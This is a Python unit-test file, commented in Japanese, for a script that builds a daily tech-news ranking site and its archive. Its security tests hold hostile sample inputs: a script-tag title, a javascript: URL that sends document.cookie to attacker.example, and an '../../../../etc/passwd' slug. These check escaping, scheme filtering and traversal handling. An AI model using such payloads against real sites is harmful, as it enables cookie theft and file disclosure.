"""build_site.py のテスト。

契約:
  build_site(repo_root, date) が
  - docs/index.html を最新ランキングで生成(記事があれば解説リンク、なければ原文のみ)
  - state/archive.json に当日エントリを追加(再実行しても重複しない)し docs/archive.html を再生成
  - state/covered.json に当日の全候補を追記(URL重複なし、14日より古いものは削除)
"""
import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))

import build_site  # noqa: E402

DATE = "2026-07-02"


def make_ranking(n_top=5, evil_title=False):
    top5 = []
    for i in range(1, n_top + 1):
        title = f"トピック{i}のタイトル"
        if evil_title and i == 1:
            title = "<script>alert('x')</script>な脆弱性"
        top5.append({
            "rank": i,
            "id": f"c{i:02d}",
            "field": ["security", "dev", "ai-llm", "infra-cloud", "it-news"][i - 1],
            "title": title,
            "url": f"https://example.com/news/{i}",
            "published_at": "2026-07-01",
            "slug": f"topic-{i}",
            "scores": {"impact": 3, "urgency": 3, "novelty": 3, "reach": 3},
            "total_score": 12,
            "hype_discount_applied": False,
            "reason": f"理由{i}。日本のSEに影響がある。",
            "article_angle": f"切り口{i}",
        })
    return {
        "schema_version": 1,
        "date": DATE,
        "top5": top5,
        "runners_up": [{"id": "c90", "title": "次点", "scores": {"impact": 2, "urgency": 2, "novelty": 2, "reach": 2}, "total_score": 8, "hype_discount_applied": False, "reason": "r", "revisit_condition": "c"}],
        "excluded": [{"id": "c91", "scores": {"impact": 1, "urgency": 1, "novelty": 1, "reach": 1}, "total_score": 4, "hype_discount_applied": False, "reason": "r"}],
        "validation": {"all_ids_accounted": True, "keys_match_schema": True, "diversity_ok": True, "security_override_count": 0, "top5_count": n_top, "notes": ""},
    }


def make_candidates():
    cands = []
    for i in range(1, 8):
        cands.append({
            "id": f"c{i:02d}",
            "field": "dev",
            "title": f"候補{i}",
            "url": f"https://example.com/news/{i}",
            "source_name": "example",
            "published_at": "2026-07-01",
            "date_source": "記事ページ記載",
            "info_type": "primary",
            "summary": "要旨",
            "why_it_matters": "重要",
            "signals": {"official": True, "multi_source": False, "hn_points": None},
        })
    return {
        "schema_version": 1, "date": DATE,
        "window": {"from": "2026-07-01T07:00+09:00", "to": "2026-07-02T07:00+09:00"},
        "candidates": cands, "backlog": [], "research_log": [],
        "self_check": {},
    }


class BuildSiteTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)
        (self.root / "state").mkdir()
        (self.root / "docs" / "articles" / DATE).mkdir(parents=True)
        self.write_json(f"state/ranking-{DATE}.json", make_ranking())
        self.write_json(f"state/candidates-{DATE}.json", make_candidates())
        # 記事はrank1〜4のみ存在させる(rank5は執筆失敗=欠番のケース)
        for i in range(1, 5):
            (self.root / "docs" / "articles" / DATE / f"topic-{i}.html").write_text(
                f"<html><body>article {i}</body></html>", encoding="utf-8")

    def tearDown(self):
        self._tmp.cleanup()

    def write_json(self, rel, obj):
        p = self.root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(json.dumps(obj, ensure_ascii=False, indent=1), encoding="utf-8")

    def read(self, rel):
        return (self.root / rel).read_text(encoding="utf-8")

    def test_index_contains_all_titles_and_links(self):
        build_site.build_site(self.root, DATE)
        html = self.read("docs/index.html")
        for i in range(1, 6):
            self.assertIn(f"トピック{i}のタイトル", html)
        # 記事がある項目は解説リンク、rank5(欠番)は解説リンクなし
        self.assertIn(f"articles/{DATE}/topic-1.html", html)
        self.assertNotIn(f"articles/{DATE}/topic-5.html", html)
        # 原文リンクは全項目にある
        for i in range(1, 6):
            self.assertIn(f"https://example.com/news/{i}", html)

    def test_html_escaping(self):
        self.write_json(f"state/ranking-{DATE}.json", make_ranking(evil_title=True))
        build_site.build_site(self.root, DATE)
        html = self.read("docs/index.html")
        self.assertNotIn("<script>alert", html)
        self.assertIn("&lt;script&gt;", html)

    def test_archive_idempotent(self):
        build_site.build_site(self.root, DATE)
        build_site.build_site(self.root, DATE)  # 再実行
        archive = json.loads(self.read("state/archive.json"))
        entries = [e for e in archive["days"] if e["date"] == DATE]
        self.assertEqual(len(entries), 1)
        self.assertEqual(len(entries[0]["items"]), 5)
        html = self.read("docs/archive.html")
        self.assertEqual(html.count("トピック1のタイトル"), 1)

    def test_covered_appends_all_candidates_and_dedupes(self):
        build_site.build_site(self.root, DATE)
        build_site.build_site(self.root, DATE)  # 再実行しても重複しない
        covered = json.loads(self.read("state/covered.json"))
        urls = [e["url"] for e in covered["covered"]]
        self.assertEqual(len(urls), len(set(urls)))
        # 全候補(7件)が記録される
        self.assertEqual(len(urls), 7)
        for e in covered["covered"]:
            self.assertEqual(set(e.keys()), {"date", "url", "title"})

    def test_covered_prunes_old_entries(self):
        self.write_json("state/covered.json", {"covered": [
            {"date": "2026-06-01", "url": "https://old.example.com/a", "title": "古い"},
            {"date": "2026-06-30", "url": "https://recent.example.com/b", "title": "新しい"},
        ]})
        build_site.build_site(self.root, DATE)
        covered = json.loads(self.read("state/covered.json"))
        urls = [e["url"] for e in covered["covered"]]
        self.assertNotIn("https://old.example.com/a", urls)   # 14日より古い→削除
        self.assertIn("https://recent.example.com/b", urls)   # 14日以内→残る

    def test_missing_ranking_raises(self):
        (self.root / f"state/ranking-{DATE}.json").unlink()
        with self.assertRaises(build_site.BuildError):
            build_site.build_site(self.root, DATE)

    def test_fewer_than_five_items(self):
        self.write_json(f"state/ranking-{DATE}.json", make_ranking(n_top=3))
        build_site.build_site(self.root, DATE)
        html = self.read("docs/index.html")
        self.assertIn("トピック3のタイトル", html)
        self.assertNotIn("トピック4のタイトル", html)

    def test_javascript_url_not_linked(self):
        """危険スキームのURLはhrefに出力しない(Stored XSS防止)。"""
        ranking = make_ranking()
        ranking["top5"][0]["url"] = "javascript:fetch('https://attacker.example/'+document.cookie)"
        self.write_json(f"state/ranking-{DATE}.json", ranking)
        build_site.build_site(self.root, DATE)
        for page in ("docs/index.html", "docs/archive.html"):
            html = self.read(page)
            self.assertNotIn('href="javascript:', html)
            self.assertNotIn("javascript:fetch", html)
        # タイトル自体は表示される
        self.assertIn("トピック1のタイトル", self.read("docs/index.html"))

    def test_missing_slug_item_still_published(self):
        """slug欠落の項目があっても、その項目を欠番扱いにして残りは公開される。"""
        ranking = make_ranking()
        del ranking["top5"][1]["slug"]
        self.write_json(f"state/ranking-{DATE}.json", ranking)
        summary = build_site.build_site(self.root, DATE)
        html = self.read("docs/index.html")
        for i in range(1, 6):
            self.assertIn(f"トピック{i}のタイトル", html)
        self.assertEqual(summary["items"], 5)

    def test_traversal_slug_treated_as_missing_article(self):
        """パス区切りを含むslugは記事なし扱い(リンクを生成しない)。"""
        ranking = make_ranking()
        ranking["top5"][0]["slug"] = "../../../../etc/passwd"
        self.write_json(f"state/ranking-{DATE}.json", ranking)
        build_site.build_site(self.root, DATE)
        html = self.read("docs/index.html")
        self.assertNotIn("../../", html)

    def test_candidates_missing_fallback_to_top5(self):
        (self.root / f"state/candidates-{DATE}.json").unlink()
        build_site.build_site(self.root, DATE)
        covered = json.loads(self.read("state/covered.json"))
        self.assertEqual(len(covered["covered"]), 5)  # top5から記録

    def test_empty_top5_still_builds(self):
        (self.root / f"state/candidates-{DATE}.json").unlink()
        self.write_json(f"state/ranking-{DATE}.json", make_ranking(n_top=0))
        summary = build_site.build_site(self.root, DATE)
        self.assertEqual(summary["items"], 0)
        self.assertTrue((self.root / "docs/index.html").exists())

    def test_bom_input_is_tolerated(self):
        """UTF-8 BOM付きのJSONでも読める(Windowsでの人手編集対策)。"""
        raw = json.dumps(make_ranking(), ensure_ascii=False)
        (self.root / f"state/ranking-{DATE}.json").write_text(raw, encoding="utf-8-sig")
        build_site.build_site(self.root, DATE)
        self.assertIn("トピック1のタイトル", self.read("docs/index.html"))


if __name__ == "__main__":
    unittest.main()
